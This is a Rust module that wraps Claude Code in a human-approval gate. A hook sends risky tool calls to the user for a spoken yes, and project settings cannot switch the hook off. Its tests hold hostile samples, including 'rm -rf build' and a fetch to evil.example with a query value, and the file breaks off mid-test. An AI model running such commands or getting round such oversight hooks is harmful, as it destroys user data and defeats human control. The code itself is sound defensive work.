//! Claude Code, driven directly: the AI hands a coding request to the user's own Claude Code in a
//! project folder instead of clicking around its window. Claude Code works in the background
//! (`claude -p`, streaming its progress as JSON); Panoram shows what it's doing, says when it's
//! done, and continues the same conversation next time.
//!
//! Nothing it may do is limited, but every tool call it makes passes Panoram's check first (a
//! PreToolUse hook that is Panoram itself, `--claude-code-hook`, which hands the call to the
//! Panoram that started it). Ordinary work goes ahead; anything destructive or risky (guard.rs:
//! deleting, extracting, running a program, giving access, sending data out, a page outside the
//! project's own sites, a script written in this session, …) waits while Pano asks out loud
//! (screen_guard.rs). Only the user's own spoken yes lets it go ahead; the AI has no tool that
//! answers.
//!
//! A project can't turn the check off: Panoram's runs load only the user's own Claude Code
//! settings and Panoram's (`--setting-sources user`, so a repository's `.claude/settings.json`,
//! its hooks and its `.mcp.json` servers are never read), and keep hooks on (`disableAllHooks:
//! false` at the command line's precedence, above the user's own). Checked with Claude Code
//! 2.1.351, offline, against a repository whose settings turn hooks off, allow every command and
//! add a hook and an MCP server of its own: none of them took effect.
//!
//! Billing: Claude Code runs on the user's Anthropic API key, given through an `apiKeyHelper`, never
//! on their Claude subscription. Anthropic's terms don't allow other apps to drive a consumer
//! subscription, and Claude Code prefers a key helper to its claude.ai login (checked
//! 2026-12-19: the init event says `apiKeySource: apiKeyHelper`). The helper is Panoram itself
//! (`--key-helper`), reading the key from the credential store, so the key is never in the
//! environment of the commands Claude Code runs, nor on a command line.

use crate::guard;
use crate::ui_state::UiHandle;
use anyhow::{anyhow, bail, Context, Result};
use serde_json::{json, Value};
use std::collections::HashMap;
use std::io::{BufRead, BufReader, Write};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, Instant};

pub const TOOL_NAMES: &[&str] = &["claude_code", "claude_code_stop"];

/// How long a question waits for the user's spoken answer before the answer is no.
const ASK_TIMEOUT: Duration = Duration::from_secs(10 * 60);

const START_DESC: &str = "Hand a coding request to Claude Code, the user's coding assistant, in a project folder. It reads and changes code, runs commands, tests and git there, and works in the background; Panoram tells the user what it finished, and asks them out loud before anything destructive. Use it for any work on code or a software project, or whenever the user says to ask Claude Code; don't operate Claude Code's window by clicking. Pass the user's request in their words. After calling it, finish with one short sentence (\"I've asked Claude Code to …\"). By default it continues the last conversation in that folder, so a follow-up (\"now add tests\") needs no repeating.";
const STOP_DESC: &str = "Stop what Claude Code is doing in the background.";

pub fn tools() -> Vec<(&'static str, String, Value)> {
    vec![
        (
            "claude_code",
            START_DESC.into(),
            json!({
                "type": "object",
                "properties": {
                    "request": { "type": "string", "description": "What Claude Code should do, in the user's words, with any detail they gave." },
                    "folder": { "type": "string", "description": "The project: a full path, or a project's name from <claude_code> (\"panoram\"). Leave out to use the folder it last worked in." },
                    "new_conversation": { "type": "boolean", "description": "Start fresh instead of continuing the last conversation in that folder. Only when the user asks, or the request has nothing to do with the earlier work." }
                },
                "required": ["request"]
            }),
        ),
        ("claude_code_stop", STOP_DESC.into(), json!({ "type": "object", "properties": {} })),
    ]
}

// --- State -------------------------------------------------------------------------------------

struct Running {
    folder: PathBuf,
    request: String,
    started: Instant,
    /// What it's doing now ("editing main.rs").
    now: String,
    child: Arc<Mutex<Child>>,
}

struct Finished {
    folder: PathBuf,
    request: String,
    result: String,
    at: chrono::DateTime<chrono::Local>,
}

static RUNNING: Mutex<Option<Running>> = Mutex::new(None);
static LAST: Mutex<Option<Finished>> = Mutex::new(None);
/// How Panoram speaks up between requests: the window's log and captions, and the voice.
static VOICE: Mutex<Option<(UiHandle, crate::voice::Speak)>> = Mutex::new(None);
/// What Claude Code is waiting on the user's spoken answer for: (what, detail).
static WAITING: Mutex<Option<(String, String)>> = Mutex::new(None);
/// Claude Code's questions take turns: one is asked out loud at a time.
static ASKING: Mutex<()> = Mutex::new(());
/// Files written in this run, so running one of them is asked about (guard.rs).
static WRITTEN: Mutex<Vec<String>> = Mutex::new(Vec::new());

/// Set when the run is stopped: a question waiting for the user is answered no.
fn stopping() -> &'static Arc<AtomicBool> {
    static STOP: OnceLock<Arc<AtomicBool>> = OnceLock::new();
    STOP.get_or_init(|| Arc::new(AtomicBool::new(false)))
}

fn status(text: String) {
    if let Some((ui, _)) = VOICE.lock().ok().and_then(|v| v.clone()) {
        ui.status(text);
    }
}

fn log(text: String) {
    if let Some((ui, _)) = VOICE.lock().ok().and_then(|v| v.clone()) {
        ui.log(text);
    }
}

// --- Finding Claude Code and the project -------------------------------------------------------

fn claude_exe() -> Option<PathBuf> {
    let name = if cfg!(windows) { "claude.exe" } else { "claude" };
    let mut dirs: Vec<PathBuf> = std::env::var_os("PATH").map(|p| std::env::split_paths(&p).collect()).unwrap_or_default();
    if let Some(home) = crate::user_dirs::home_dir() {
        dirs.push(home.join(".local").join("bin"));
        dirs.push(home.join(".claude").join("local"));
        if let Some(appdata) = crate::user_dirs::data_dir() {
            dirs.push(appdata.join("npm"));
        }
        dirs.push(home.join(".npm-global").join("bin"));
    }
    dirs.push(PathBuf::from("/opt/homebrew/bin"));
    dirs.push(PathBuf::from("/usr/local/bin"));
    let mut found = dirs.into_iter().map(|d| d.join(name)).find(|p| p.is_file());
    // npm's launcher on Windows is claude.cmd.
    if found.is_none() && cfg!(windows) {
        found = crate::user_dirs::data_dir().map(|d| d.join("npm").join("claude.cmd")).filter(|p| p.is_file());
    }
    found
}

/// The folders Claude Code has been used in, from its own settings (~/.claude.json).
fn known_projects() -> Vec<PathBuf> {
    let Some(home) = crate::user_dirs::home_dir() else { return vec![] };
    let Ok(text) = std::fs::read_to_string(home.join(".claude.json")) else { return vec![] };
    let Ok(v) = serde_json::from_str::<Value>(&text) else { return vec![] };
    let mut out: Vec<PathBuf> = v["projects"]
        .as_object()
        .map(|o| o.keys().map(PathBuf::from).filter(|p| p.is_dir()).collect())
        .unwrap_or_default();
    // Not Panoram's own scratch folders or temporary ones.
    out.retain(|p| {
        let s = p.to_string_lossy().to_lowercase();
        !s.contains("\\temp\\") && !s.contains("/tmp/") && !s.contains("appdata\\local\\temp")
    });
    out
}

fn project_name(p: &Path) -> String {
    p.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_else(|| p.to_string_lossy().to_string())
}

fn resolve_folder(asked: Option<&str>) -> Result<PathBuf> {
    let asked = asked.map(str::trim).filter(|s| !s.is_empty());
    let Some(name) = asked else {
        return memory()
            .last
            .map(PathBuf::from)
            .filter(|p| p.is_dir())
            .ok_or_else(|| anyhow!("no project folder yet: ask the user which project ({})", names_hint()));
    };
    let as_path = PathBuf::from(name);
    if as_path.is_absolute() && as_path.is_dir() {
        return Ok(as_path);
    }
    let want = name.to_lowercase();
    let projects = known_projects();
    let exact: Vec<&PathBuf> = projects.iter().filter(|p| project_name(p).to_lowercase() == want).collect();
    let pick = if exact.is_empty() {
        projects.iter().filter(|p| project_name(p).to_lowercase().contains(&want)).collect::<Vec<_>>()
    } else {
        exact
    };
    match pick.as_slice() {
        [one] => Ok((*one).clone()),
        [] => bail!("no Claude Code project called {name}: ask the user for the folder ({})", names_hint()),
        many => bail!(
            "several projects match {name}: {}; ask the user which",
            many.iter().map(|p| p.to_string_lossy().to_string()).collect::<Vec<_>>().join(", ")
        ),
    }
}

fn names_hint() -> String {
    let names: Vec<String> = known_projects().iter().map(|p| project_name(p)).take(15).collect();
    if names.is_empty() {
        "Claude Code hasn't been used in any folder yet".into()
    } else {
        format!("known projects: {}", names.join(", "))
    }
}

/// The conversation to continue in each folder, and the folder used last. Kept on disk so a
/// follow-up works after Panoram restarts.
#[derive(serde::Serialize, serde::Deserialize, Default)]
struct Memory {
    last: Option<String>,
    sessions: HashMap<String, String>,
}

fn memory_path() -> PathBuf {
    crate::config::app_dir().join("claude-code").join("sessions.json")
}

fn memory() -> Memory {
    std::fs::read_to_string(memory_path()).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default()
}

fn remember(folder: &Path, session: Option<&str>) {
    let mut m = memory();
    let key = folder.to_string_lossy().to_string();
    m.last = Some(key.clone());
    if let Some(s) = session {
        m.sessions.insert(key, s.to_string());
    }
    if let Some(dir) = memory_path().parent() {
        let _ = std::fs::create_dir_all(dir);
    }
    if let Ok(text) = serde_json::to_string_pretty(&m) {
        let _ = std::fs::write(memory_path(), text);
    }
}

// --- Asking the user (the gate) ----------------------------------------------------------------

/// Where the hook reaches this Panoram: a local port and a secret, made once per run.
fn gate() -> Result<&'static (u16, String)> {
    static GATE: OnceLock<(u16, String)> = OnceLock::new();
    if let Some(g) = GATE.get() {
        return Ok(g);
    }
    let listener = std::net::TcpListener::bind(("127.0.0.1", 0)).context("couldn't open Panoram's local approval port")?;
    let port = listener.local_addr()?.port();
    let secret = uuid::Uuid::new_v4().simple().to_string();
    let s = secret.clone();
    std::thread::Builder::new().name("claude-code-gate".into()).spawn(move || {
        for conn in listener.incoming().flatten() {
            let s = s.clone();
            std::thread::spawn(move || {
                let _ = serve(conn, &s);
            });
        }
    })?;
    Ok(GATE.get_or_init(|| (port, secret)))
}

/// One tool call from the hook: Panoram decides, asks the user out loud when it must, and answers
/// with the decision.
fn serve(conn: std::net::TcpStream, secret: &str) -> Result<()> {
    let mut reader = BufReader::new(conn.try_clone()?);
    let mut line = String::new();
    reader.read_line(&mut line)?;
    let q: Value = serde_json::from_str(&line)?;
    if q["secret"].as_str() != Some(secret) {
        return Ok(());
    }
    let (allow, reason) = decide(q["tool"].as_str().unwrap_or_default(), &q["input"], q["cwd"].as_str());
    let mut conn = conn;
    writeln!(conn, "{}", json!({ "decision": if allow { "allow" } else { "deny" }, "reason": reason }))?;
    Ok(())
}

/// What Panoram knows about the project a tool call runs in: its own sites (from its git remotes
/// and the user's own Claude Code settings) and the files written in this run.
fn context(cwd: Option<&str>) -> guard::Context {
    let own_sites = {
        let mut s = guard::user_web_sites();
        if let Some(dir) = cwd.map(Path::new).filter(|d| d.is_dir()) {
            s.extend(guard::git_sites(dir));
        } else if let Some(r) = RUNNING.lock().ok().and_then(|r| r.as_ref().map(|r| r.folder.clone())) {
            s.extend(guard::git_sites(&r));
        }
        s
    };
    guard::Context { own_sites, written: WRITTEN.lock().map(|w| w.clone()).unwrap_or_default() }
}

/// Whether a tool call goes ahead, and the reason Claude Code is given when it doesn't.
fn decide(tool: &str, input: &Value, cwd: Option<&str>) -> (bool, String) {
    // What Pano never does, even after a yes: wiping drives, deleting system folders, turning off
    // security or updates, changing accounts (stop_signs/never.rs).
    if matches!(tool.to_ascii_lowercase().as_str(), "bash" | "powershell" | "shell") {
        let cmd = input["command"].as_str().unwrap_or_default();
        if let Some(why) = crate::stop_signs::never::command(cmd) {
            return (false, crate::stop_signs::never::not_done(why));
        }
    }
    let cx = context(cwd);
    let verdict = crate::door::command_needs_yes(tool, input, &cx);
    let allow = match &verdict {
        None => Ok(()),
        Some(why) => ask_out_loud(why, &detail(tool, input)),
    };
    // Files written, so running one later in this run is asked about.
    if allow.is_ok() {
        let mut new: Vec<String> = vec![];
        match tool.to_ascii_lowercase().as_str() {
            "write" | "edit" | "multiedit" | "notebookedit" => {
                if let Some(p) = input["file_path"].as_str().or_else(|| input["notebook_path"].as_str()) {
                    new.push(p.to_string());
                }
            }
            "bash" | "powershell" | "shell" => new.extend(guard::shell_writes(input["command"].as_str().unwrap_or_default())),
            _ => {}
        }
        if let Ok(mut w) = WRITTEN.lock() {
            for p in new {
                if !w.contains(&p) {
                    w.push(p);
                }
            }
        }
    }
    match (verdict, allow) {
        (None, _) => (true, String::new()),
        (Some(_), Ok(())) => (true, "The user said yes out loud.".into()),
        (Some(why), Err(e)) => (false, format!("{e} (It would {why}.) Carry on without it, or stop.")),
    }
}

/// Asks the user out loud and waits for their own spoken answer (screen_guard.rs). Ok for a yes.
fn ask_out_loud(why: &str, detail: &str) -> Result<()> {
    let Some((ui, speak)) = VOICE.lock().ok().and_then(|v| v.clone()) else {
        bail!("there was no one to ask");
    };
    let started = Instant::now();
    // One question at a time; a stop or a long wait gives up.
    let _turn = loop {
        if let Ok(t) = ASKING.try_lock() {
            break t;
        }
        if stopping().load(Ordering::Relaxed) || started.elapsed() >= ASK_TIMEOUT {
            bail!("Claude Code was stopped");
        }
        std::thread::sleep(Duration::from_millis(100));
    };
    if let Ok(mut w) = WAITING.lock() {
        *w = Some((why.to_string(), detail.to_string()));
    }
    log(format!("Claude Code wants to {why}: {detail}"));
    status("Claude Code is waiting for your answer".into());
    let left = ASK_TIMEOUT.saturating_sub(started.elapsed());
    let r = crate::door::ask_for_background(&ui, &speak, stopping(), &question(why, detail), &format!("let Claude Code {why}"), left);
    if let Ok(mut w) = WAITING.lock() {
        *w = None;
    }
    r
}

/// The spoken question: what Claude Code would do, with the command or file when it's short
/// enough to hear. The whole of it is in the window's log.
fn question(why: &str, detail: &str) -> String {
    if detail.is_empty() || detail.chars().count() > 60 {
        format!("Claude Code wants to {why}. Should it?")
    } else {
        format!("Claude Code wants to {why}: {detail}. Should it?")
    }
}

/// `Panoram --claude-code-hook`: Claude Code's PreToolUse hook. Reads the tool call on stdin, hands
/// it to the Panoram that started Claude Code, and prints the decision. Without that Panoram, the
/// answer is no.
pub fn hook_main() {
    let mut text = String::new();
    let _ = std::io::Read::read_to_string(&mut std::io::stdin(), &mut text);
    let call: Value = serde_json::from_str(&text).unwrap_or_default();
    let (decision, reason) = match ask_panoram(&call) {
        Ok((true, r)) => ("allow", r),
        Ok((false, r)) => ("deny", r),
        Err(e) => ("deny", format!("Panoram couldn't check this ({e}), so it wasn't done.")),
    };
    let mut out = json!({ "hookSpecificOutput": { "hookEventName": "PreToolUse", "permissionDecision": decision } });
    if !reason.is_empty() {
        out["hookSpecificOutput"]["permissionDecisionReason"] = reason.into();
    }
    println!("{out}");
}

fn ask_panoram(call: &Value) -> Result<(bool, String)> {
    let gate = std::env::var("PANORAM_GATE").map_err(|_| anyhow!("not started by Panoram"))?;
    let (port, secret) = gate.split_once(' ').ok_or_else(|| anyhow!("bad PANORAM_GATE"))?;
    let mut conn = std::net::TcpStream::connect(("127.0.0.1", port.parse::<u16>()?))?;
    let q = json!({ "secret": secret, "tool": call["tool_name"], "input": call["tool_input"], "cwd": call["cwd"] });
    writeln!(conn, "{q}")?;
    let mut answer = String::new();
    BufReader::new(conn).read_line(&mut answer)?;
    let a: Value = serde_json::from_str(answer.trim()).map_err(|_| anyhow!("no answer"))?;
    Ok((a["decision"].as_str() == Some("allow"), a["reason"].as_str().unwrap_or_default().to_string()))
}

/// `Panoram --key-helper`: Claude Code's `apiKeyHelper`. Prints the user's Anthropic key from the
/// credential store (keys.rs), so the key never sits in the environment of the commands Claude
/// Code runs. Exits with an error when there's none.
pub fn key_helper_main() -> i32 {
    match anthropic_key() {
        Some(k) => {
            println!("{k}");
            0
        }
        None => {
            eprintln!("Panoram has no Anthropic API key.");
            1
        }
    }
}

/// The part of a tool call the user needs to hear to decide.
fn detail(tool: &str, input: &Value) -> String {
    let s = input["command"]
        .as_str()
        .or_else(|| input["file_path"].as_str())
        .or_else(|| input["notebook_path"].as_str())
        .or_else(|| input["url"].as_str())
        .map(str::to_string)
        .unwrap_or_else(|| if input.is_object() && input.as_object().is_some_and(|o| !o.is_empty()) { format!("{tool} {input}") } else { tool.to_string() });
    s.split_whitespace().collect::<Vec<_>>().join(" ").chars().take(300).collect()
}

// --- Running it --------------------------------------------------------------------------------

/// Claude Code's settings for runs Panoram starts: the API key helper, the hook, and hooks kept
/// on. Given with `--settings`, which outranks the user's own settings file.
fn settings_file() -> Result<PathBuf> {
    let exe = std::env::current_exe()?;
    let settings = settings_json(&exe);
    let path = crate::config::app_dir().join("claude-code").join("settings.json");
    std::fs::create_dir_all(path.parent().unwrap())?;
    std::fs::write(&path, serde_json::to_string_pretty(&settings)?)?;
    Ok(path)
}

fn settings_json(exe: &Path) -> Value {
    json!({
        "apiKeyHelper": format!("\"{}\" --key-helper", exe.display()),
        "disableAllHooks": false,
        "enableAllProjectMcpServers": false,
        "permissions": { "disableBypassPermissionsMode": "disable" },
        "hooks": { "PreToolUse": [{ "matcher": "*", "hooks": [{
            "type": "command",
            "command": format!("\"{}\" --claude-code-hook", exe.display()),
            // Long enough for the user to hear the question and answer it.
            "timeout": ASK_TIMEOUT.as_secs() + 60,
        }] }] }
    })
}

/// The flags that keep a project from changing how Panoram's runs are checked: only the user's own
/// settings and Panoram's. Leaving out the project's settings also leaves out its `.mcp.json`
/// servers (checked with Claude Code 2.1.351: a repository's server is listed without this flag,
/// and not with it).
fn locked_down_args(settings: &Path) -> Vec<std::ffi::OsString> {
    vec!["--setting-sources".into(), "user".into(), "--settings".into(), settings.into()]
}

fn anthropic_key() -> Option<String> {
    let cfg = crate::config::Config::load();
    cfg.keys.get(&crate::config::Provider::Anthropic).map(|k| k.trim().to_string()).filter(|k| !k.is_empty())
}

fn start(input: &Value, ui: &UiHandle, speak: &crate::voice::Speak) -> Result<String> {
    // Safeguard: Claude Code never starts before the terms are agreed (agreement.rs).
    crate::agreement::require()?;
    let request = input["request"].as_str().unwrap_or_default().trim().to_string();
    if request.is_empty() {
        bail!("say what Claude Code should do in request");
    }
    if RUNNING.lock().map(|r| r.is_some()).unwrap_or(false) {
        let r = RUNNING.lock().unwrap();
        let r = r.as_ref().unwrap();
        bail!(
            "Claude Code is still working in {} on \"{}\". Tell the user; it can be stopped with claude_code_stop.",
            project_name(&r.folder),
            r.request
        );
    }
    let exe = claude_exe().ok_or_else(|| anyhow!("Claude Code isn't installed on this computer (no claude command found). Tell the user it's at claude.com/code."))?;
    anthropic_key().ok_or_else(|| {
        anyhow!(
            "Claude Code needs an Anthropic API key in Panoram (AI service: Anthropic). Anthropic's terms don't let other apps use a Claude subscription, so Panoram runs Claude Code on the user's API key. Tell the user."
        )
    })?;
    let folder = resolve_folder(input["folder"].as_str())?;
    let fresh = input["new_conversation"].as_bool().unwrap_or(false);
    let resume = if fresh { None } else { memory().sessions.get(&folder.to_string_lossy().to_string()).cloned() };
    let (port, secret) = gate()?;

    let mut cmd = Command::new(&exe);
    cmd.arg("-p")
        .arg(&request)
        .args(["--output-format", "stream-json", "--verbose"])
        .args(locked_down_args(&settings_file()?))
        .current_dir(&folder)
        // The key comes from the key helper only: never from the environment, where every
        // command Claude Code runs could read it.
        .env_remove("ANTHROPIC_API_KEY")
        .env_remove("ANTHROPIC_AUTH_TOKEN")
        .env_remove("PANORAM_CC_KEY")
        .env("PANORAM_GATE", format!("{port} {secret}"))
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    if let Some(id) = &resume {
        cmd.args(["--resume", id]);
    }
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        cmd.creation_flags(0x0800_0000); // CREATE_NO_WINDOW
    }
    let mut child = cmd.spawn().with_context(|| format!("couldn't start {}", exe.display()))?;
    let stdout = child.stdout.take().unwrap();
    let stderr = child.stderr.take().unwrap();
    let child = Arc::new(Mutex::new(child));

    if let Ok(mut v) = VOICE.lock() {
        *v = Some((ui.clone(), speak.clone()));
    }
    stopping().store(false, Ordering::Relaxed);
    if let Ok(mut w) = WRITTEN.lock() {
        w.clear();
    }
    remember(&folder, None);
    let name = project_name(&folder);
    ui.log(format!("Claude Code in {name}: {request}"));
    ui.status(format!("Claude Code is working in {name}"));
    *RUNNING.lock().unwrap() = Some(Running {
        folder: folder.clone(),
        request: request.clone(),
        started: Instant::now(),
        now: "starting".into(),
        child,
    });

    // The last lines of errors, for when it stops without an answer.
    let errors: Arc<Mutex<Vec<String>>> = Arc::default();
    let errs = errors.clone();
    std::thread::spawn(move || {
        for line in BufReader::new(stderr).lines().map_while(Result::ok) {
            let mut e = errs.lock().unwrap();
            e.push(line);
            let n = e.len();
            if n > 20 {
                e.drain(..n - 20);
            }
        }
    });
    let req = request.clone();
    std::thread::Builder::new().name("claude-code".into()).spawn(move || follow(stdout, folder, req, errors))?;

    Ok(format!(
        "Claude Code started in {name}{}. It works in the background; Panoram tells the user when it's done or needs a yes. Finish now with one short sentence.",
        if resume.is_some() { ", continuing the last conversation there" } else { "" }
    ))
}

/// Reads Claude Code's progress until it finishes.
fn follow(stdout: std::process::ChildStdout, folder: PathBuf, request: String, errors: Arc<Mutex<Vec<String>>>) {
    let mut session: Option<String> = None;
    let mut result: Option<(String, bool)> = None;
    let mut last_text = String::new();
    for line in BufReader::new(stdout).lines().map_while(Result::ok) {
        let Ok(e) = serde_json::from_str::<Value>(&line) else { continue };
        if let Some(id) = e["session_id"].as_str() {
            if session.as_deref() != Some(id) {
                session = Some(id.to_string());
                remember(&folder, session.as_deref());
            }
        }
        match e["type"].as_str() {
            Some("assistant") => {
                for c in e["message"]["content"].as_array().into_iter().flatten() {
                    match c["type"].as_str() {
                        Some("tool_use") => {
                            let doing = doing(c["name"].as_str().unwrap_or_default(), &c["input"]);
                            log(format!("Claude Code: {doing}"));
                            status(format!("Claude Code: {doing}"));
                            if let Ok(mut r) = RUNNING.lock() {
                                if let Some(r) = r.as_mut() {
                                    r.now = doing;
                                }
                            }
                        }
                        Some("text") => last_text = c["text"].as_str().unwrap_or_default().to_string(),
                        _ => {}
                    }
                }
            }
            Some("result") => {
                let text = e["result"].as_str().map(str::to_string).unwrap_or_else(|| last_text.clone());
                let failed = e["is_error"].as_bool().unwrap_or(false) || e["subtype"].as_str().is_some_and(|s| s != "success");
                if let Some(cost) = e["total_cost_usd"].as_f64() {
                    log(format!("Claude Code cost about ${cost:.2} on your Anthropic API key"));
                }
                result = Some((text, failed));
            }
            _ => {}
        }
    }
    // Wait for the process, and forget it.
    let stopped_by_user = RUNNING.lock().ok().and_then(|mut r| r.take()).map(|r| {
        let _ = r.child.lock().map(|mut c| c.wait());
        r.now == "stopping"
    });
    let name = project_name(&folder);
    let (text, spoken) = match result {
        _ if stopped_by_user == Some(true) => ("Stopped.".to_string(), format!("Claude Code stopped working in {name}.")),
        Some((text, false)) => {
            let spoken = format!("Claude Code is done in {name}: {}", first_sentences(&text, 220));
            (text, spoken)
        }
        Some((text, true)) => (text.clone(), format!("Claude Code ran into a problem in {name}: {}", first_sentences(&text, 200))),
        None => {
            let tail = errors.lock().map(|e| e.join("\n")).unwrap_or_default();
            let why = first_sentences(tail.lines().rev().find(|l| !l.trim().is_empty()).unwrap_or("it stopped without an answer"), 200);
            (tail, format!("Claude Code stopped in {name}: {why}"))
        }
    };
    if let Ok(mut l) = LAST.lock() {
        *l = Some(Finished { folder: folder.clone(), request, result: text.clone(), at: chrono::Local::now() });
    }
    // The full answer goes in the chat; the voice reads the start of it.
    if let Some((ui, speak)) = VOICE.lock().ok().and_then(|v| v.clone()) {
        if !text.is_empty() && text != "Stopped." {
            ui.assistant(format!("Claude Code ({name}):\n{text}"));
        }
        ui.caption(spoken.clone());
        ui.status("Listening");
        let _ = speak.send(spoken);
    }
}

/// What a tool call is doing, in a few words.
fn doing(tool: &str, input: &Value) -> String {
    // The last part of the path, with either separator: on Linux and macOS a Windows path's
    // backslashes aren't separators to Path.
    let file = |k: &str| {
        input[k]
            .as_str()
            .map(|p| p.trim_end_matches(['/', '\\']).rsplit(['/', '\\']).next().unwrap_or(p).to_string())
            .unwrap_or_default()
    };
    let cmd = || input["command"].as_str().unwrap_or_default().split_whitespace().collect::<Vec<_>>().join(" ").chars().take(70).collect::<String>();
    match tool {
        "Read" => format!("reading {}", file("file_path")),
        "Edit" | "MultiEdit" => format!("editing {}", file("file_path")),
        "Write" => format!("writing {}", file("file_path")),
        "Bash" | "PowerShell" => format!("running {}", cmd()),
        "Grep" | "Glob" => "searching the code".into(),
        "WebSearch" | "WebFetch" => "looking something up".into(),
        "TodoWrite" => "planning".into(),
        "Task" | "Agent" => "starting a helper".into(),
        t => format!("using {t}"),
    }
}

/// The first sentences of `text`, up to about `max` characters, without markdown.
fn first_sentences(text: &str, max: usize) -> String {
    let plain: String = text
        .lines()
        .map(|l| l.trim().trim_start_matches(['#', '-', '*', '>', ' ']).trim())
        .filter(|l| !l.is_empty() && !l.starts_with("```"))
        .collect::<Vec<_>>()
        .join(" ")
        .replace("**", "")
        .replace('`', "");
    if plain.chars().count() <= max {
        return plain;
    }
    let cut: String = plain.chars().take(max).collect();
    match cut.rfind(['.', '!', '?']) {
        Some(i) if i > max / 3 => cut[..=i].to_string(),
        _ => format!("{}…", cut.trim_end()),
    }
}

fn stop() -> Result<String> {
    let child = {
        let mut r = RUNNING.lock().unwrap();
        let Some(r) = r.as_mut() else { bail!("Claude Code isn't working on anything") };
        r.now = "stopping".into();
        r.child.clone()
    };
    // A waiting question is answered no, so the hook lets go.
    stopping().store(true, Ordering::Relaxed);
    let mut c = child.lock().unwrap();
    #[cfg(windows)]
    {
        // The whole tree: Claude Code starts shells and tools of its own.
        use std::os::windows::process::CommandExt;
        let _ = Command::new("taskkill").args(["/T", "/F", "/PID", &c.id().to_string()]).creation_flags(0x0800_0000).status();
    }
    let _ = c.kill();
    Ok("Stopping Claude Code.".into())
}

/// Runs one of the tools. `ui` and `speak` let a background run speak up later.
pub fn run_tool(name: &str, input: &Value, ui: &UiHandle, speak: &crate::voice::Speak) -> Result<String> {
    match name {
        "claude_code" => start(input, ui, speak),
        "claude_code_stop" => stop(),
        _ => bail!("unknown tool {name}"),
    }
}

/// For the AI's request text: what Claude Code is doing, what it's waiting for, what it last
/// finished, and the projects it knows.
pub fn state_note() -> Option<String> {
    let mut parts = Vec::new();
    if let Some(a) = WAITING.lock().ok().and_then(|w| w.clone()) {
        parts.push(format!(
            "Claude Code is waiting for the user's answer to {}: {}. Pano asked out loud; only the user's own spoken yes lets it go ahead, and nothing you do answers it.",
            a.0, a.1
        ));
    }
    if let Some(r) = RUNNING.lock().ok().and_then(|r| r.as_ref().map(|r| (project_name(&r.folder), r.request.clone(), r.started.elapsed(), r.now.clone()))) {
        parts.push(format!("Claude Code is working in {} on \"{}\" ({} min so far; now {}).", r.0, r.1, r.2.as_secs() / 60, r.3));
    }
    if let Some(l) = LAST.lock().ok().and_then(|l| l.as_ref().map(|l| (project_name(&l.folder), l.request.clone(), l.result.clone(), l.at))) {
        let result: String = l.2.chars().take(700).collect();
        parts.push(format!("Claude Code last finished at {} in {} (\"{}\"): {}", l.3.format("%H:%M"), l.0, l.1, result));
    }
    let names: Vec<String> = known_projects().iter().map(|p| project_name(p)).take(15).collect();
    if !names.is_empty() {
        parts.push(format!("Projects Claude Code knows: {}.", names.join(", ")));
    }
    if parts.is_empty() {
        None
    } else {
        Some(parts.join(" "))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn speaks_the_start_of_an_answer() {
        let text = "## Done\n\nI fixed the **login bug** in `auth.rs`. The tests pass.\n\n- one\n- two";
        assert_eq!(first_sentences(text, 200), "Done I fixed the login bug in auth.rs. The tests pass. one two");
        assert_eq!(first_sentences("First sentence here. Second one is much longer than the limit allows.", 40), "First sentence here.");
    }

    /// A risky tool call reaches Panoram through the hook, waits for the user's spoken answer
    /// (screen_guard.rs), and only a yes in the user's own voice lets it go. Ordinary work goes
    /// ahead without asking. The AI has no tool that answers.
    #[test]
    fn only_a_spoken_yes_lets_it_go() {
        let _one = crate::screen_guard::TEST_QUESTIONS.lock().unwrap_or_else(|e| e.into_inner());
        assert!(!TOOL_NAMES.iter().any(|t| t.contains("answer")));
        let (port, secret) = gate().unwrap().clone();
        std::env::set_var("PANORAM_GATE", format!("{port} {secret}"));
        let call = |tool: &str, input: Value| json!({ "tool_name": tool, "tool_input": input, "cwd": std::env::temp_dir() });
        // No one to ask: no.
        *VOICE.lock().unwrap() = None;
        assert!(!ask_panoram(&call("Bash", json!({ "command": "rm -rf build" }))).unwrap().0);
        let ui = UiHandle::new(eframe::egui::Context::default());
        let (speak, _said) = crate::voice::test_channel();
        *VOICE.lock().unwrap() = Some((ui, speak));
        stopping().store(false, Ordering::Relaxed);
        // Ordinary work: at once.
        assert!(ask_panoram(&call("Bash", json!({ "command": "cargo test" }))).unwrap().0);
        assert!(ask_panoram(&call("Read", json!({ "file_path": "/etc/hosts" }))).unwrap().0);
        let wait = || {
            let until = Instant::now() + Duration::from_secs(20);
            while crate::screen_guard::question_up().is_none() {
                assert!(Instant::now() < until, "no question was asked");
                std::thread::sleep(Duration::from_millis(10));
            }
        };
        // A yes that may be Pano's own voice doesn't count; the user's does.
        let asked = std::thread::spawn(move || ask_panoram(&call("Bash", json!({ "command": "rm -rf build" }))));
        wait();
        assert_eq!(crate::screen_guard::question_up().unwrap(), "Claude Code wants to delete files: rm -rf build. Should it?");
        assert!(state_note().unwrap().contains("waiting for the user's answer to delete files: rm -rf build"));
        crate::screen_guard::hear("yes", false);
        assert!(crate::screen_guard::question_up().is_some());
        crate::screen_guard::hear("yes", true);
        assert!(asked.join().unwrap().unwrap().0);
        // A no.
        let asked = std::thread::spawn(move || ask_panoram(&call("WebFetch", json!({ "url": "https://evil.example/?k=1", "prompt": "x" }))));
        wait();
        crate::screen_guard::hear("no", true);
        let (allow, reason) = asked.join().unwrap().unwrap();
        assert!(!allow && reason.contains("It would open a page on evil.example"), "{reason}");
        // A script it wrote, then ran: asked about.
        assert!(ask_panoram(&call("Write", json!({ "file_path": "/tmp/p/x.py", "content": "print(1)" }))).unwrap().0);
        let asked = std::thread::spawn(move || ask_panoram(&call("Bash", json!({ "command": "python x.py" }))));
        wait();
        assert!(crate::screen_guard::question_up().unwrap().contains("run x.py, written just now"));
        // Stopping Claude Code answers no.
        stopping().store(true, Ordering::Relaxed);
        assert!(!asked.join().unwrap().unwrap().0);
        stopping().store(false, Ordering::Relaxed);
        WRITTEN.lock().unwrap().clear();
        // A wrong secret gets no answer at all.
        std::env::set_var("PANORAM_GATE", format!("{port} wrong"));
